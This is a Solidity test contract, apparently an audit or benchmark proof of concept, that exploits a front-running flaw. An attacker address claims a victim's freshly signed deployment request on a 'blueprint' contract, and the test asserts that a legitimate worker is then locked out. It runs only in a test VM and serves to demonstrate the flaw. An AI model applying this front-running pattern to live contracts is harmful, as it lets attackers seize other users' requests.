// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address legitWorker = address(0xCAFE);
        uint256 victimPk = 0xA11CE;

        _attacker(attacker);

        // Baseline: a legitimate worker can claim a fresh signed deployment request.
        bytes32 pidA = keccak256("project-A");
        bytes32 reqA = _submitSignedRequest(pidA, victimPk, "proposal-A", "https://a.example");

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Attack: relayer submits victim's signed request, attacker worker immediately claims it.
        bytes32 pidB = keccak256("project-B");
        bytes32 reqB = _submitSignedRequest(pidB, victimPk, "proposal-B", "https://b.example");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // A fresh legitimate claim on the attacked request must now fail.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legitimate worker could still claim after attacker pickup");
    }

    function _submitSignedRequest(bytes32 pid, uint256 pk, string memory proposal, string memory url)
        private
        returns (bytes32)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }
}

